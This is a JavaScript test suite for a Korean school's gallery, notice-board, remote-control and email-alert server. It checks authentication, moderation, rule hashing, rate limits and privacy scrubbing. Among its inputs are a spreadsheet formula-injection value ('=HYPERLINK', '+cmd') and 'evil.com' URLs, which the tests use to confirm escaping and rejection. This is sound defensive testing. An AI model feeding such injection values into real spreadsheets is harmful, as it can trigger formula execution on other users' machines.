ok(!JSON.stringify(readIdx()).includes('박선생'), 'index.json 어디에도 숨긴 이름 없음');
ok(!Object.keys(gh.files).some(p => p.indexOf(up2.id) >= 0 && /thumb/.test(p)), 'preset 그림은 저장소 파일을 만들지 않아요');

r = post({ action: 'galleryHide', atk, id: up1.id, hide: true });
ok(r.ok && r.status === '비공개' && readIdx().apps.find(a => a.id === up1.id).status === 'hidden' && gh.files['apps/' + up1.id + '/app.html.txt'], '비공개 전환(index status=hidden, 파일은 남김)');
r = post({ action: 'galleryBlocklist' });
ok(r.ok && r.ids.indexOf(up1.id) >= 0 && r.ids.indexOf(up2.id) < 0, '차단 목록(POST galleryBlocklist)에 비공개 id');
// 「유용해요」 수(2026-12-23): 업무 홈 서버만 보낼 수 있고, 숫자만 나가요
{
  const key = 'k'.repeat(44), realHash = E.ctx.GAL_LIKES_KEY_HASH; ok(/^[0-9a-f]{64}$/.test(realHash), '유용해요: 열쇠 지문이 채워져 있어요(64자)');
  ok(JSON.stringify(r.likes) === '{}', '유용해요: 처음에는 빈 목록');
  for (const bad of [undefined, '', key, 'x'.repeat(44), { a: 1 }, realHash]) eq(post({ action: 'galleryLikesPut', key: bad, likes: { 'l-math': 9 } }).error, 'key', '유용해요: 열쇠가 틀리면 거절(' + String(bad).slice(0, 6) + ')');
  E.ctx.GAL_LIKES_KEY_HASH = E.ctx.msgHash_(key);
  let q = post({ action: 'galleryLikesPut', key, likes: { 'l-math': 3, 'g-20261205-001': '2', 'l-zero': 0, 'l-neg': -4, '<b>': 5, 'l-nan': 'x', 'l-big': 1e9, note: { t: '댓글' } } });
  ok(q.ok && q.n === 2, '유용해요: 이상한 값은 버리고 2개만 저장'); q = post({ action: 'galleryBlocklist' });
  ok(JSON.stringify(q.likes) === JSON.stringify({ 'g-20261205-001': 2, 'l-math': 3 }) && q.ids.indexOf(up1.id) >= 0, '유용해요: 숨김 목록 답에 숫자가 함께 와요');
  const many = {}; for (let i = 0; i < 900; i++) many['g-20261205-' + i + '-aaaaaaaaaaaa'] = 9999;
  q = post({ action: 'galleryLikesPut', key, likes: many }); ok(q.n === 200 && JSON.stringify(post({ action: 'galleryBlocklist' }).likes).length < 9000, '유용해요: 저장 칸 크기(9KB)를 넘지 않아요');
  ok(post({ action: 'galleryLikesPut', key, likes: {} }).n === 0 && JSON.stringify(post({ action: 'galleryBlocklist' }).likes) === '{}', '유용해요: 통째로 바꿔 적어요'); E.ctx.GAL_LIKES_KEY_HASH = realHash;
}
eq(post({ action: 'galleryHide', atk, id: up1.id, hide: true }).error, 'state', '이미 비공개인 것을 또 비공개 → 안내');
ok(post({ action: 'galleryHide', atk, id: up1.id, hide: false }).status === '게시' && post({ action: 'galleryBlocklist' }).ids.indexOf(up1.id) < 0, '다시 공개하면 차단 목록에서 빠져요');
r = post({ action: 'galleryDelete', atk, id: up1.id });
ok(r.ok && r.status === '삭제' && !gh.files['apps/' + up1.id + '/app.html.txt'] && !gh.files['apps/' + up1.id + '/thumb.jpg'] && !readIdx().apps.some(a => a.id === up1.id), '삭제: 저장소 파일·그림·index 항목 삭제');
ok(post({ action: 'galleryBlocklist' }).ids.indexOf(up1.id) >= 0 && !post({ action: 'galleryList', atk }).done.some(x => x.id === up1.id), '삭제된 id 는 차단 목록에 남고 목록에서는 숨겨요');

const up3 = post(withMeta({ token: 'd'.repeat(32), tok: 'd'.repeat(32) }, { title: '반려 시험' }));
eq(post({ action: 'galleryReject', atk, id: up3.id, reason: '' }).error, 'empty', '사유 없는 반려는 거절');
ok(post({ action: 'galleryReject', atk, id: up3.id, reason: '학생 이름이 보여요. 가짜 이름으로 바꿔 주세요.' }).status === '반려', '반려');
r = post({ action: 'galleryMine', token: 'd'.repeat(32) });
ok(r.ok && r.items.length === 1 && r.items[0].status === '반려' && /학생 이름/.test(r.items[0].reason), '올린 선생님이 반려 사유를 봐요');
r = post({ action: 'galleryMine', token: TOK2 });
ok(r.items.length === 1 && r.items[0].reason === '' && r.items[0].status === '게시', '다른 기기 것은 안 보여요');
ok(!sheets['갤러리파일'].d.some(x => x[0] === up3.id), '반려 뒤 파일 조각 삭제');
eq(post({ action: 'galleryApprove', atk, id: up3.id }).error, 'state', '반려된 것은 승인 못 해요');
ok(post({ action: 'galleryDelete', atk, id: up3.id }).ok, '반려된 것 삭제(저장소 호출 없이)');

const up4 = post(withMeta({ token: 'e'.repeat(32), tok: 'e'.repeat(32) }, { title: '=HYPERLINK("x")', desc: '+cmd' }));
ok(up4.ok && String(sheets['갤러리접수'].d[sheets['갤러리접수'].d.length - 1][4]).startsWith("'="), '= 로 시작하는 제목은 시트에 따옴표를 붙여 저장');
ok(post({ action: 'galleryList', atk }).wait.some(x => x.id === up4.id && !x.title.startsWith("'")), '목록으로 읽을 때는 따옴표를 떼요');

/* ═════ 3. 주의사항 고치기 ═════ */
{ // 사용법 영상(선택): 올리기에서 받고, 허용 밖 주소는 거절, 접수 시트 끝 칸에 기록
  const T2 = 'd'.repeat(32), VU = 'https://drive.google.com/file/d/1AbCdEfGhIjKlMnOp/view?usp=sharing';
  let rv = post(withMeta({ token: T2, tok: T2 }, { title: '영상 있는 것', videoUrl: VU, videoTitle: '사용법', manualUrl: VU, manualTitle: '설명서' }));
  ok(rv.ok, '영상 링크가 있는 올리기 접수'); const rowV = S.d.find(x => x[0] === rv.id);
  ok(rowV && rowV.length >= 28 && JSON.parse(rowV[26]).u === VU && JSON.parse(rowV[26]).t === '사용법', '접수 시트 27번째 칸에 영상 기록'); ok(JSON.parse(rowV[27]).u === VU && JSON.parse(rowV[27]).t === '설명서', '접수 시트 28번째 칸에 설명서 기록');
  rv = post(withMeta({ token: T2, tok: T2 }, { title: '나쁜 영상', videoUrl: 'https://evil.com/a.mp4' })); eq([rv.ok, rv.error], [false, 'video'], '허용 밖 영상 주소는 거절'); rv = post(withMeta({ token: T2, tok: T2 }, { title: '나쁜 설명서', manualUrl: 'https://evil.com/a.pdf' })); eq([rv.ok, rv.error], [false, 'manual'], '허용 밖 설명서 주소는 거절');
  rv = post(withMeta({ token: T2, tok: T2 }, { title: '영상 없는 것' })); ok(rv.ok, '영상 칸이 없어도 접수'); ok(S.d.find(x => x[0] === rv.id)[26] === '' && S.d.find(x => x[0] === rv.id)[27] === '', '영상·설명서 칸 빈값');
}
section('주의사항 고치기 · 원문 해시');
const edited = JSON.parse(JSON.stringify(rules.rules));
edited.items.find(i => i.id === 'R-review').text = '승인 뒤에 전시관에 올라가요(고침).';
r = post({ action: 'galleryRules', atk, rules: edited });
ok(r.ok && r.version === V0 + 1 && r.hash !== rules.hash && r.gh === 'ok', '저장: 판 2, 해시 바뀜, 저장소 rules.json 커밋');
const repoRaw = Buffer.from(gh.files['rules.json'].b64, 'base64').toString('utf8');
ok(JSON.parse(repoRaw).version === V0 + 1 && sha256(repoRaw) === r.hash, '저장소 rules.json 원문의 sha256 = 서버가 알려 준 해시(갤러리 창이 계산하는 값)');
const now2 = post({ action: 'galleryRules' });
ok(now2.version === V0 + 1 && now2.hash === r.hash && now2.raw === repoRaw, '공개 읽기가 새 판(원문 포함)');
eq(sheets['주의사항판'].d.length, 2, '시트 「주의사항판」에 판 보관');
r = post(base({ token: 'f'.repeat(32), tok: 'f'.repeat(32) }));
eq([r.ok, r.error], [false, 'rules'], '옛 판으로 동의한 올리기는 rules');
r = post(base({ token: 'f'.repeat(32), tok: 'f'.repeat(32), rulesVersion: V0 + 1, rulesHash: 'e'.repeat(64) }));
eq([r.ok, r.error], [false, 'rules'], '판 2 인데 원문 해시가 다르면 rules');
r = post(withMeta({ token: 'f'.repeat(32), tok: 'f'.repeat(32), rulesVersion: V0 + 1, rulesHash: now2.hash }, { title: '새판' }));
ok(r.ok && sheets['갤러리동의'].d[sheets['갤러리동의'].d.length - 1][4] === V0 + 1, '새 판으로 동의하면 접수(동의 기록에 판 2)');
const bad = JSON.parse(JSON.stringify(edited)); bad.checks['C-eval'].severity = 'warn';
eq(post({ action: 'galleryRules', atk, rules: bad }).error, 'rules', '막기 점검을 낮추는 저장은 거절');
eq(post({ action: 'galleryRules' }).version, V0 + 1, '거절되면 판은 그대로');
r = post(base({ token: '1'.repeat(32), tok: '1'.repeat(32), rulesVersion: V0 + 1, rulesHash: now2.hash, meta: Object.assign({}, base().meta, { title: '킬스위치' }) }));
const ks = JSON.parse(JSON.stringify(JSON.parse(repoRaw))); ks.killSwitch = true;
ok(post({ action: 'galleryRules', atk, rules: ks }).ok, 'killSwitch 저장');
r = post(withMeta({ token: '2'.repeat(32), tok: '2'.repeat(32), rulesVersion: V0 + 2, rulesHash: post({ action: 'galleryRules' }).hash }, { title: '멈춤' }));
eq([r.ok, r.error], [false, 'closed'], 'killSwitch 이면 올리기 거절');


/* ═════ 3b. 폰 관리자 앱: 정문소식·통계를 atk 로(2026-12-05) ═════ */
section('정문소식 관리·통계 읽기를 로그인 열쇠(atk)로');
{
  const EA = makeEnv(); EA.props.ADMIN_PIN = '246810'; EA.props.MSG_PIN = '987654';
  const lg = EA.post({ action: 'msgLogin', pin: '987654', label: '시험' }); ok(lg.ok && lg.atk, '관리자 로그인(msgLogin)');
  const A = lg.atk, BAD = 'z'.repeat(48);
  // 날짜는 오늘 기준(한국 시각)으로 만들어요 — 고정 날짜면 그날이 지난 뒤 「학생 전광판(앞으로 60일)」에서 빠져 시험이 낡아요
  const ymdK = (off) => new Date(Date.now() + 9 * 3600000 + off * 86400000).toISOString().slice(0, 10).replace(/-/g, '');
  const row = { start: ymdK(1), end: ymdK(3), title: '현장체험학습 안내', student: '12월 8일 현장체험학습을 가요', teacher: '', target: 'student', course: '전체', kind: '월간', place: '', dept: '', show: 'Y' };
  let x = EA.post({ action: 'adminList', atk: A }); ok(x.ok && Array.isArray(x.items) && x.items.length === 0 && x.max.text === 300, 'atk 로 정문소식 목록 읽기(adminList)');
  x = EA.post({ action: 'add', atk: A, row }); ok(x.ok && x.saved.length === 1, 'atk 로 정문소식 추가');
  const nid = x.saved[0];
  x = EA.post({ action: 'adminList', atk: A }); ok(x.items.length === 1 && x.items[0].id === nid && x.items[0].student === row.student && x.items[0].show === 'Y', '추가한 줄이 목록에 같은 필드로 보여요');
  x = EA.post({ action: 'update', atk: A, row: Object.assign({}, row, { id: nid, student: '12월 8일 체험학습, 도시락을 챙겨요', show: 'N' }) }); ok(x.ok, 'atk 로 수정(숨김 포함)');
  x = EA.post({ action: 'adminList', atk: A }); ok(x.items[0].student === '12월 8일 체험학습, 도시락을 챙겨요' && x.items[0].show === 'N', '수정·숨김이 저장돼요');
  const tick = () => Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 3); // 캐시 세대(GEN=Date.now())가 같은 밀리초로 겹치지 않게
  tick();
  const st0 = JSON.parse(EA.ctx.doGet({ parameter: { mode: 'student', days: '60' } }).getContent()); ok(st0.ok && st0.items.length === 0, '숨긴 줄은 학생 전광판 읽기에서 빠져요');
  tick(); x = EA.post({ action: 'update', atk: A, row: Object.assign({}, row, { id: nid, student: '12월 8일 체험학습, 도시락을 챙겨요', show: 'Y' }) }); ok(x.ok, '다시 보이게');
  tick();
  const st1 = JSON.parse(EA.ctx.doGet({ parameter: { mode: 'student', days: '60' } }).getContent()); ok(st1.items.length === 1 && st1.items[0].text.indexOf('도시락') > 0, '보이는 줄은 보드(doGet student)에 같은 문구로 나와요');
  x = EA.post({ action: 'add', atk: A, row: Object.assign({}, row, { student: '가'.repeat(301) }) }); eq([x.ok, x.error], [false, 'text'], '서버 글자 제한(300자)은 atk 로도 지켜져요');
  x = EA.post({ action: 'add', atk: A, row: Object.assign({}, row, { title: '', student: '', teacher: '' }) }); eq([x.ok, x.error], [false, 'title'], '빈 문구는 서버가 거절');
  x = EA.post({ action: 'delete', atk: A, id: nid }); ok(x.ok && x.deleted === nid, 'atk 로 삭제');
  x = EA.post({ action: 'adminList', atk: A }); eq(x.items.length, 0, '삭제하면 목록에서 사라져요');
  // 잘못된 열쇠
  ['adminList', 'add', 'update', 'delete'].forEach(a => { const r2 = EA.post({ action: a, atk: BAD, row, id: 'x' }); eq([r2.ok, r2.error], [false, 'auth'], '잘못된 atk 로 ' + a + ' 는 auth 로 거절'); });
  x = EA.post({ action: 'add', atk: BAD, pin: '246810', row }); eq([x.ok, x.error], [false, 'auth'], '열쇠가 틀리면 PIN 이 맞아도 열쇠 오류(조용히 PIN 으로 넘어가지 않아요)');
  eq(EA.post({ action: 'adminList', atk: A }).items.length, 0, '거절된 요청은 시트에 아무것도 쓰지 않아요');
  // 기존 PIN 방식
  x = EA.post({ action: 'add', pin: '246810', row }); ok(x.ok && x.saved.length === 1, '기존 방식: ADMIN_PIN 으로 추가');
  const pid = x.saved[0];
  x = EA.post({ action: 'adminList', pin: '246810' }); ok(x.ok && x.items.length === 1, '기존 방식: ADMIN_PIN 으로 adminList');
  x = JSON.parse(EA.ctx.doGet({ parameter: { mode: 'admin', pin: '246810' } }).getContent()); ok(x.ok && x.items.length === 1, '기존 방식: doGet mode=admin&pin');
  x = EA.post({ action: 'update', pin: '246810', row: Object.assign({}, row, { id: pid, title: '고침' }) }); ok(x.ok, '기존 방식: PIN 으로 수정');
  x = EA.post({ action: 'delete', pin: '246810', id: pid }); ok(x.ok, '기존 방식: PIN 으로 삭제');
  x = EA.post({ action: 'add', pin: 'wrong', row }); eq([x.ok, x.error], [false, 'pin'], '기존 방식: 틀린 PIN 은 pin 오류');
  x = EA.post({ action: 'add', row }); eq([x.ok, x.error], [false, 'pin'], 'PIN 도 열쇠도 없으면 거절');
  // 통계(읽기 전용)
  const todayS = new Date(Date.now() + 9 * 3600000).toISOString().slice(0, 10), yS = new Date(Date.now() + 9 * 3600000 - 86400000 * 3).toISOString().slice(0, 10), oldS = new Date(Date.now() + 9 * 3600000 - 86400000 * 20).toISOString().slice(0, 10);
  x = EA.post({ action: 'msgAdminStats', atk: A, days: 7 }); ok(x.ok && x.visits.has === false && x.hasCls === false && x.cls.length === 0, '통계: 자료가 없으면 비어 있어요(시트를 새로 만들지도 않아요)');
  ok(!EA.sheets['방문합계'] && !EA.sheets['반통계'], '통계 읽기는 탭을 만들지 않아요');
  EA.sheets['방문합계'] = (function () { const sh = EA.ctx.SpreadsheetApp.getActiveSpreadsheet().insertSheet('방문합계'); sh.d = [['날짜', '기기 수'], ['전체', 321], ['세기 시작', oldS], ['', ''], [oldS, 5], [yS, 12], [todayS, 7]]; return sh; })();
  EA.sheets['반통계'] = (function () { const sh = EA.ctx.SpreadsheetApp.getActiveSpreadsheet().insertSheet('반통계'); sh.d = [['날짜', '반', '기기', '사용분', '시간대분', '기능열기(JSON)', '활동완료', '활동단계', '내려받기', '방문', '마지막기록', '앱판'],
    [todayS, '초6-1', 'devaaaa1', 100, '', '{"meal":4,"dust":2}', 3, 5, 1, 2, '', 'v'], [todayS, '초6-1', 'devaaaa2', 20, '', '{"meal":1}', 0, 0, 0, 1, '', 'v'], [yS, '초5-2', 'devbbbb1', 50, '', '{"calendar":6}', 2, 4, 0, 3, '', 'v'], [oldS, '초6-1', 'devaaaa1', 999, '', '{"meal":99}', 9, 9, 9, 9, '', 'v']]; return sh; })();
  x = EA.post({ action: 'msgAdminStats', atk: A, days: 7 });
  ok(x.ok && x.days === 7 && x.visits.today === 7 && x.visits.total === 321 && x.visits.sum === 19 && x.visits.days.length === 2, '통계 7일: 방문 오늘 7 · 합 19 · 전체 321');
  eq(x.cls.map(c => [c.c, c.min, c.v]), [['초6-1', 120, 3], ['초5-2', 50, 3]], '통계 7일: 반별 사용 분·방문(기간 밖은 빠져요)');
  eq([x.feat.meal, x.feat.dust, x.feat.calendar], [5, 2, 6], '통계 7일: 기능별 열기 횟수');
  x = EA.post({ action: 'msgAdminStats', atk: A, days: 30 }); ok(x.visits.sum === 24 && x.feat.meal === 104 && x.daily.length === 3, '통계 30일은 더 넓게 합쳐요');
  x = EA.post({ action: 'msgAdminStats', atk: A, days: 1 }); ok(x.visits.sum === 7 && x.cls.length === 1 && x.cls[0].min === 120, '통계 오늘 하루');
  ok(!JSON.stringify(x).match(/devaaaa|devbbbb/), '통계에는 기기 번호가 들어 있지 않아요');
  x = EA.post({ action: 'msgAdminStats', atk: BAD, days: 7 }); eq([x.ok, x.error], [false, 'auth'], '통계: 잘못된 atk 는 auth');
  x = EA.post({ action: 'msgAdminStats', days: 7 }); eq([x.ok, x.error], [false, 'auth'], '통계: 열쇠가 없으면 auth');
  x = EA.post({ action: 'msgAdminStats', pin: '246810', days: 7 }); eq([x.ok, x.error], [false, 'auth'], '통계: PIN 만으로는 이 동작을 못 써요(PIN 방식은 별도 통계 웹 앱 classStatGet)');
  ok(x.gal === undefined, '실패 응답에 통계 숫자가 없어요');
  x = EA.post({ action: 'msgAdminStats', atk: A, days: 7 }); ok(x.gal && x.gal.wait === 0 && x.gal.pub === 0, '에이랩 건수 필드가 있어요(접수 없음)');
}

/* ═════ 3b2. 행사 자료 관리(폰 관리자 앱, atk) ═════ */
section('행사 자료 목록·추가·수정·삭제를 로그인 열쇠(atk)로');
{
  const EV = makeEnv(); EV.props.ADMIN_PIN = '246810'; EV.props.MSG_PIN = '987654';
  const A = EV.post({ action: 'msgLogin', pin: '987654', label: '시험' }).atk;
  let x = EV.post({ action: 'evtList', atk: A }); ok(x.ok && x.items.length === 0 && x.types.join() === '포스터,사진,영상,문서', 'evtList(atk): 빈 목록 + 종류');
  x = EV.post({ action: 'evtSet', atk: A, row: { date: '20261218', title: '학예회 포스터', type: '포스터', link: 'https://drive.google.com/file/d/1AbCdEfGhIjKlMnOpQrStUv/view?usp=sharing', aud: 'both' } });
  ok(x.ok && x.saved.length === 1, 'evtSet(atk) 추가'); const eid = x.saved[0];
  x = EV.post({ action: 'evtList', atk: A }); ok(x.items.length === 1 && x.items[0].link === 'drive:1AbCdEfGhIjKlMnOpQrStUv' && x.items[0].aud === 'both', '드라이브 링크는 파일 ID 로 바꿔 저장');
  x = EV.post({ action: 'evtSet', atk: A, row: { id: eid, date: '20261218', title: '학예회 포스터(고침)', type: '포스터', link: 'drive:1AbCdEfGhIjKlMnOpQrStUv', aud: 'teacher' } }); ok(x.ok, 'evtSet(atk) 수정');
  x = EV.post({ action: 'evtSet', atk: A, row: { date: '20261218', title: '열쇠 든 주소', type: '포스터', link: 'https://x.example.com/a.png?token=abc', aud: 'both' } }); eq([x.ok, x.error], [false, 'link'], '열쇠가 든 그림 주소는 거절(기존 규칙 그대로)');
  x = EV.post({ action: 'evtList', atk: 'z'.repeat(48) }); eq([x.ok, x.error], [false, 'auth'], '틀린 atk 로 evtList 는 auth');
  x = EV.post({ action: 'evtList', pin: '246810' }); ok(x.ok && x.items[0].title === '학예회 포스터(고침)' && x.items[0].aud === 'teacher', 'evtList 는 ADMIN_PIN 으로도(기존 방식)');
  x = JSON.parse(EV.ctx.doGet({ parameter: { action: 'evtGet', mode: 'admin', pin: '246810' } }).getContent()); ok(x.ok && x.items.length === 1, 'GET evtGet mode=admin 그대로');
  x = EV.post({ action: 'evtDelete', atk: A, id: eid }); ok(x.ok && x.deleted === eid, 'evtDelete(atk)');
  eq(EV.post({ action: 'evtList', atk: A }).items.length, 0, '지우면 목록에서 사라져요');
}

/* ═════ 3c. 상황판 원격 제어(ctlGet/ctlSet, 2026-12-05) ═════ */
section('상황판 원격 제어: ctlGet 공개 읽기 · ctlSet 관리자 열쇠');
{
  const EC = makeEnv(); EC.props.MSG_PIN = '987654';
  const A = EC.post({ action: 'msgLogin', pin: '987654', label: '시험' }).atk, BAD = 'z'.repeat(48);
  let g0 = EC.post({ action: 'ctlGet' });
  ok(g0.ok && g0.rev === 0 && g0.c.reloadNonce === null && g0.c.sound.master === null && g0.c.breakWins.recess === null, '처음 ctlGet: rev 0, 모두 null(기기 설정 따르기)');
  eq(Object.keys(g0.c).sort(), ['breakWins', 'hardReload', 'reloadNonce', 'sound'], 'ctlGet 은 허용된 네 묶음만 돌려줘요');
  ok(!EC.sheets['상황판제어'], 'ctlGet 은 시트를 만들지도 읽지도 않아요');
  eq(EC.post({ action: 'ctlGet', rev: 0 }), { ok: true, same: true }, 'rev 가 같으면 {ok:true, same:true}만');
  const gG = JSON.parse(EC.ctx.doGet({ parameter: { action: 'ctlGet', rev: '0' } }).getContent()); eq(gG, { ok: true, same: true }, 'GET ?action=ctlGet&rev=0 도 같아요');
  // 열쇠 없음·틀림
  let x = EC.post({ action: 'ctlSet', set: { sound: { master: false } } }); eq([x.ok, x.error], [false, 'auth'], 'atk 없는 ctlSet 은 auth 로 거절');
  x = EC.post({ action: 'ctlSet', atk: BAD, set: { sound: { master: false } } }); eq([x.ok, x.error], [false, 'auth'], '틀린 atk 는 auth');
  x = EC.post({ action: 'ctlSet', pin: '987654', set: { sound: { master: false } } }); eq([x.ok, x.error], [false, 'auth'], 'PIN 만으로는 ctlSet 못 해요');
  eq(EC.post({ action: 'ctlGet' }).rev, 0, '거절되면 rev 그대로');
  // 허용 키
  x = EC.post({ action: 'ctlSet', atk: A, set: { sound: { master: false, volume: 40 } }, by: '관리자 앱' });
  ok(x.ok && x.rev === 1 && x.c.sound.master === false && x.c.sound.volume === 40 && x.c.sound.voice === null && /^관리자 앱 #[0-9a-f]{6}$/.test(x.by), 'ctlSet 소리: rev 1, 바꾼 것만 바뀌고 나머지는 null');
  let g1 = EC.post({ action: 'ctlGet', rev: 0 }); ok(g1.rev === 1 && g1.c.sound.volume === 40 && g1.at > 0 && g1.by === undefined, 'ctlGet 이 새 값(바꾼 사람은 공개 읽기에 없음)');
  eq(EC.post({ action: 'ctlGet', rev: 1 }), { ok: true, same: true }, '새 rev 와 같으면 same');
  x = EC.post({ action: 'ctlSet', atk: A, set: { breakWins: { song: false, lunch: true } } }); ok(x.ok && x.rev === 2 && x.c.breakWins.song === false && x.c.breakWins.lunch === true && x.c.sound.volume === 40, '쉬는 시간 창: 앞서 바꾼 소리 값은 남아요');
  x = EC.post({ action: 'ctlSet', atk: A, set: { reloadNonce: 1765000000000 } }); ok(x.ok && x.rev === 3 && x.c.reloadNonce === 1765000000000, '새로고침 신호(reloadNonce)');
  x = EC.post({ action: 'ctlSet', atk: A, set: { hardReload: 1765000000001 } }); ok(x.ok && x.rev === 4 && x.c.hardReload === 1765000000001, '강제 재시작 신호(hardReload)');
  x = EC.post({ action: 'ctlSet', atk: A, set: { sound: { master: null }, breakWins: { song: null } } }); ok(x.ok && x.rev === 5 && x.c.sound.master === null && x.c.breakWins.song === null && x.c.breakWins.lunch === true, 'null 로 되돌리기(기기 설정 따르기)');
  // 범위 밖·모르는 키
  const before = JSON.stringify(EC.post({ action: 'ctlGet' }));
  [[{ sound: { volume: 101 } }, 'range'], [{ sound: { volume: -1 } }, 'range'], [{ sound: { volume: 40.5 } }, 'range'], [{ sound: { volume: '40' } }, 'range'], [{ sound: { master: 'off' } }, 'range'],
   [{ breakWins: { recess: 1 } }, 'range'], [{ reloadNonce: 0 }, 'range'], [{ reloadNonce: -5 }, 'range'], [{ reloadNonce: 'now' }, 'range'], [{ hardReload: 1.5 }, 'range'], [{ sound: [] }, 'range'],
   [{ pin: '1234' }, 'key'], [{ sound: { bell: false } }, 'key'], [{ breakWins: { dayopen: false } }, 'key'], [{ link: 'https://x' }, 'key'], [{ sound: { master: false }, secret: 'x' }, 'key'],
   [{}, 'empty'], [null, 'empty'], [{ sound: {} }, 'empty']].forEach(([set, code]) => {
    const r2 = EC.post({ action: 'ctlSet', atk: A, set }); eq([r2.ok, r2.error], [false, code], '거절: ' + JSON.stringify(set));
  });
  eq(JSON.stringify(EC.post({ action: 'ctlGet' })), before, '거절된 요청은 값·rev 를 바꾸지 않아요(일부만 적용되지도 않아요)');
  const log = EC.sheets['상황판제어'].d; ok(log.length === 1 + 6 && log[0].join() === 'rev,시각,수정자,키,값', '시트 「상황판제어」를 처음 쓸 때 만들고 바꾼 키마다 한 줄(rev·시각·수정자·키·값)');
  ok(log.slice(1).every(r => /#[0-9a-f]{6}$/.test(r[2])) && log[1][3] === 'sound' && log[1][4] === '{"master":false,"volume":40}', '기록에 바꾼 사람(열쇠 앞 6자리)·키·값');
  ok(!JSON.stringify(EC.post({ action: 'ctlGet' })).match(/#|관리자 앱|pin|atk|by/i), '공개 읽기에는 바꾼 사람·열쇠 흔적이 없어요');
  // 캐시가 비어도(만료) 속성에서 같은 값
  delete EC.cache['ctl:v1']; const g2 = EC.post({ action: 'ctlGet' }); ok(g2.rev === 5 && g2.c.breakWins.lunch === true, '캐시가 비면 스크립트 속성에서 읽어요(시트 아님)');
  // 저장된 값이 망가져도 공개 읽기는 허용 모양만
  EC.props.CTL_STATE = JSON.stringify({ rev: 9, at: 1, c: { sound: { master: 'x', volume: 500 }, breakWins: { recess: false, evil: true }, pin: '1234', reloadNonce: 'a' } }); delete EC.cache['ctl:v1'];
  const g3 = EC.post({ action: 'ctlGet' }); ok(g3.rev === 9 && g3.c.sound.master === null && g3.c.sound.volume === null && g3.c.breakWins.recess === false && !('evil' in g3.c.breakWins) && !('pin' in g3.c) && g3.c.reloadNonce === null, '망가진 저장값도 허용 모양으로만 내보내요');
  // 너무 잦은 쓰기
  let busy = null; for (let i = 0; i < 35; i++) { const r3 = EC.post({ action: 'ctlSet', atk: A, set: { sound: { volume: i } } }); if (!r3.ok) { busy = r3; break; } }
  ok(busy && busy.error === 'busy', '1분에 30번 넘게 바꾸면 busy');
  x = EC.post({ action: 'ctlNope', atk: A }); eq([x.ok, x.error], [false, 'action'], '모르는 ctl 동작은 거절');
}

/* ═════ 3d. 메일 알림(2026-12-05) ═════ */
section('메일 알림: 10분 묶음 · 하루 한도 · 개인정보 없음 · 실패해도 접수 성공');
{
  const EN = makeEnv(); EN.props.MSG_PIN = '987654';
  const A = EN.post({ action: 'msgLogin', pin: '987654', label: '시험' }).atk;
  const st = () => JSON.parse(EN.props.NOTIFY_STATE || '{}');
  const later = () => { const s = st(); s.last -= 601000; EN.props.NOTIFY_STATE = JSON.stringify(s); if (EN.cache['ntf:due']) EN.cache['ntf:due'] = String(+EN.cache['ntf:due'] - 601000); }; // 10분이 지난 것처럼(시각 기록·캐시 모두)
  const SECRET = '010-1234-5678 김비밀 학생이 보낸 비밀 이야기';
  const TOKU = 'u'.repeat(32), TOKV = 'v'.repeat(32);
  ok(EN.post({ action: 'msgHello', token: TOKU, name: '초6-1', kind: 'class' }).ok, '사용자 등록');
  let r = EN.post({ action: 'msgSend', token: TOKU, text: SECRET }); ok(r.ok, '새 메시지 접수');
  eq(EN.mail.sent.length, 1, '첫 접수에 바로 메일 1통');
  let m = EN.mail.sent[0];
  ok(m.to === 'teacher@school.test' && /새 메시지 1건/.test(m.subject) && /에이랩 승인 대기 0건/.test(m.subject), '받는 사람: NOTIFY_EMAIL 이 없으면 배포 계정 · 제목에 건수');
  ok(m.body.indexOf('https://viceom81.github.io/meal-tray/weather/admin/') >= 0, '본문에 관리자 앱 주소');
  ok(m.body.indexOf('김비밀') < 0 && m.body.indexOf('010') < 0 && m.body.indexOf('비밀 이야기') < 0 && m.body.indexOf('초6-1') < 0 && m.subject.indexOf('초6-1') < 0, '메시지 내용·이름·연락처는 메일에 없어요');
  // 10분 안의 접수는 모아요
  ok(EN.post({ action: 'msgHello', token: TOKV, name: '교과 음악', kind: 'staff' }).ok, '두 번째 사용자');
  EN.post({ action: 'msgSend', token: TOKV, text: '두 번째 글이에요' }); EN.post({ action: 'msgSend', token: TOKU, text: '세 번째 글이에요' });
  eq(EN.mail.sent.length, 1, '10분 안의 접수는 메일을 더 보내지 않아요');
  eq([st().msg, st().gal], [2, 0], '대기 숫자를 모아 둬요(메시지 2)');
  eq(EN.post({ action: 'ctlGet' }).ok, true, '보드 ctlGet 이 와도 10분 전이면 그대로');
  eq(EN.mail.sent.length, 1, '10분 전에는 ctlGet 이 와도 안 보내요');
  // 에이랩 접수(10분 안)
  let up = EN.post(withMeta({ token: 'w'.repeat(32), tok: 'w'.repeat(32), name: '김올림' }, { title: '아주아주 긴 프로그램 제목 0123456789 abc' }));
  ok(up.ok, '에이랩 접수 성공(10분 안)'); eq(EN.mail.sent.length, 1, '에이랩 접수도 10분 안이면 모아 둬요');
  // 10분 뒤 보드 ctlGet 이 묶음 메일을 보내요(트리거 없이)
  later(); EN.post({ action: 'ctlGet', rev: 0 });
  eq(EN.mail.sent.length, 2, '10분이 지난 뒤 첫 ctlGet 때 모아 둔 것을 한 통으로');
  m = EN.mail.sent[1];
  ok(/에이랩 승인 대기 1건/.test(m.subject) && /새 메시지 2건/.test(m.subject), '묶음 메일: 에이랩 1 · 메시지 2');
  const tline = m.body.split('\n').find(l => /^\s+- /.test(l)) || '';
  ok(tline.indexOf('아주아주 긴 프로그램 제목 0123456789 abc') >= 0, '프로그램 제목이 들어가요');
  eq(EN.ctx.ntfTitle_('가'.repeat(30) + 'ABCDEFGHIJKLMNOP\n=수식'), '가'.repeat(30) + 'ABCDEFGHIJ', '제목은 앞 40자만(줄바꿈·뒤쪽은 잘라요)');
  ok(m.body.indexOf('김올림') < 0 && m.body.indexOf('두 번째 글') < 0, '올린 사람 이름·글 내용은 없어요');
  eq([st().msg, st().gal], [0, 0], '보낸 뒤 대기 숫자는 0');
  // 다음 접수(10분 지난 뒤 첫 이벤트)도 바로
  later(); EN.post({ action: 'msgSend', token: TOKV, text: '네 번째 글이에요' }); eq(EN.mail.sent.length, 3, '10분 지난 뒤 첫 접수는 바로 한 통');
  // 메일 실패해도 접수 성공
  EN.mail.fail = true; later();
  r = EN.post({ action: 'msgSend', token: TOKU, text: '메일이 실패해도 접수돼요' }); ok(r.ok && r.id, '메일이 실패해도 메시지 접수는 성공');
